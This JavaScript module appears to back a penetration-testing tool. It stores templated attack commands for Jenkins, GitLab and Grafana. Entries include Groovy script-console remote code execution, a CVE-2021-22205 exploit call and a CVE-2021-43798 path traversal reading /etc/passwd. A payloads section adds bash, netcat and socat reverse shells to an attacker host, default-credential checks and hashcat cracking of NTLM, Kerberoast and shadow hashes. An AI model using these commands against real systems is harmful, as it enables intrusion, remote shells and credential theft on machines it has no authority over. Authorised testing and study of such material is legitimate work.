export const cicdCommands = {
  jenkins: {
    reconnaissance: [
      { name: 'Nmap Jenkins', cmd: 'nmap -sV -sC -p 8080,8443,50000 {{target}}', desc: 'Jenkins detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'API check', cmd: 'curl -s http://{{target}}:8080/api/json', desc: 'Check unauthenticated API', source: 'hacktricks' },
      { name: 'List jobs', cmd: 'curl -s http://{{target}}:8080/api/json?tree=jobs[name]', desc: 'List Jenkins jobs', source: 'hacktricks' },
      { name: 'Script console', cmd: 'curl -s http://{{target}}:8080/script', desc: 'Check Groovy console', source: 'hacktricks' },
      { name: 'List users', cmd: 'curl -s http://{{target}}:8080/asynchPeople/api/json', desc: 'List users', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'Default creds', cmd: 'curl -u admin:admin http://{{target}}:8080/api/json', desc: 'Test default creds', source: 'hacktricks' },
      { name: 'Groovy RCE', cmd: 'curl -d "script=println+new+ProcessBuilder([sh,-c,id]).start().text" http://{{user}}:{{password}}@{{target}}:8080/script', desc: 'RCE via Groovy', source: 'hacktricks' },
    ],
  },
  gitlab: {
    reconnaissance: [
      { name: 'Nmap GitLab', cmd: 'nmap -sV -sC -p 80,443 {{target}}', desc: 'GitLab detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'Public projects', cmd: 'curl -s http://{{target}}/api/v4/projects?visibility=public', desc: 'List public projects', source: 'hacktricks' },
      { name: 'Public users', cmd: 'curl -s http://{{target}}/api/v4/users', desc: 'List users', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'CVE-2021-22205', cmd: 'python3 CVE-2021-22205.py -t http://{{target}} -c {{command}}', desc: 'GitLab RCE via ExifTool', source: 'exploit-db', cve: 'CVE-2021-22205' },
    ],
  },
  grafana: {
    reconnaissance: [
      { name: 'Nmap Grafana', cmd: 'nmap -sV -p 3000 {{target}}', desc: 'Grafana detection', source: 'nmap-docs' },
    ],
    enumeration: [
      { name: 'Default login', cmd: 'curl -u admin:admin http://{{target}}:3000/api/org', desc: 'Test default creds', source: 'hacktricks' },
      { name: 'Data sources', cmd: 'curl -u {{user}}:{{password}} http://{{target}}:3000/api/datasources', desc: 'List data sources', source: 'hacktricks' },
    ],
    exploitation: [
      { name: 'CVE-2021-43798 LFI', cmd: 'curl --path-as-is http://{{target}}:3000/public/plugins/alertlist/../../../../../../../../etc/passwd', desc: 'Grafana file read', source: 'hacktricks', cve: 'CVE-2021-43798' },
    ],
  },
};

export const payloads = {
  reverseShells: [
    { name: 'Bash TCP', cmd: 'bash -i >& /dev/tcp/{{lhost}}/{{lport}} 0>&1', desc: 'Bash reverse shell', source: 'payloadsallthethings' },
    { name: 'nc mkfifo', cmd: 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {{lhost}} {{lport}} >/tmp/f', desc: 'Netcat FIFO shell', source: 'payloadsallthethings' },
    { name: 'Socat TTY', cmd: 'socat TCP:{{lhost}}:{{lport}} EXEC:/bin/bash,pty,stderr,setsid,sigint,sane', desc: 'Socat with TTY', source: 'payloadsallthethings' },
  ],
  hashCracking: [
    { name: 'NTLM', cmd: 'hashcat -m 1000 hashes.txt /usr/share/wordlists/rockyou.txt', desc: 'Crack NTLM', source: 'tool-docs' },
    { name: 'Kerberos TGS', cmd: 'hashcat -m 13100 hashes.txt /usr/share/wordlists/rockyou.txt', desc: 'Crack Kerberoast', source: 'tool-docs' },
    { name: 'SHA-512', cmd: 'hashcat -m 1800 hashes.txt /usr/share/wordlists/rockyou.txt', desc: 'Crack Linux shadow', source: 'tool-docs' },
  ],
  fileTransfer: [
    { name: 'Python HTTP', cmd: 'python3 -m http.server {{port}}', desc: 'Python HTTP server', source: 'hacktricks' },
    { name: 'SMB share', cmd: 'impacket-smbserver share . -smb2support', desc: 'Start SMB share', source: 'hacktricks' },
  ],
};
